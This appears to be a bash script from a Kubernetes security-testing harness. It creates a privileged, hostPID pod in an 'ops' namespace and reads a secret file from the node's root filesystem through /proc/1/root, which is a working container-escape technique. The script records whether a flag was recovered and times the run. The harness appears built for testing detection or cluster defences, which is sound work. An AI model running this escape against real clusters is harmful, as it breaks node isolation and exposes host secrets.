#!/usr/bin/env bash
# S2 / variant A: privileged + hostPID pod, read the node file via exec + /proc/1/root.
# Run window (create -> read); pod teardown happens AFTER the window.
SCENARIO="s2-privileged-pod"; VARIANT="a"; NS="ops"; SA="deployer"
source "$(dirname "${BASH_SOURCE[0]}")/../lib.sh"
RUN_ID="${SCENARIO}-${VARIANT}-$(rid)"
POD="pwn-${VARIANT}-$(rid | tr '[:upper:]' '[:lower:]')"
make_kubeconfig "$NS" "$SA"

START=$(ts); echo "[$RUN_ID] start"
cat <<EOF | k apply -f - >/dev/null 2>&1 || true
apiVersion: v1
kind: Pod
metadata:
  name: $POD
  namespace: $NS
spec:
  hostPID: true
  restartPolicy: Never
  containers:
  - name: c
    image: busybox:1.36
    command: ["sleep", "3600"]
    securityContext:
      privileged: true
EOF
for _ in $(seq 30); do [[ "$(k get pod "$POD" -o jsonpath='{.status.phase}' 2>/dev/null || true)" == Running ]] && break; sleep 2; done
# privileged + hostPID => PID 1 is the host init, so /proc/1/root is the node root.
FLAG=$(kexec "$POD" -- cat /proc/1/root/node-secret-s2.txt 2>/dev/null || true)
END=$(ts)

[[ "$FLAG" == FLAG-* ]] && G=yes || G=no
echo "[$RUN_ID] end goal=$G recovered='$FLAG'"
record_run "$G"
k delete pod "$POD" --wait=false --ignore-not-found >/dev/null 2>&1 || true   # teardown, outside the run window
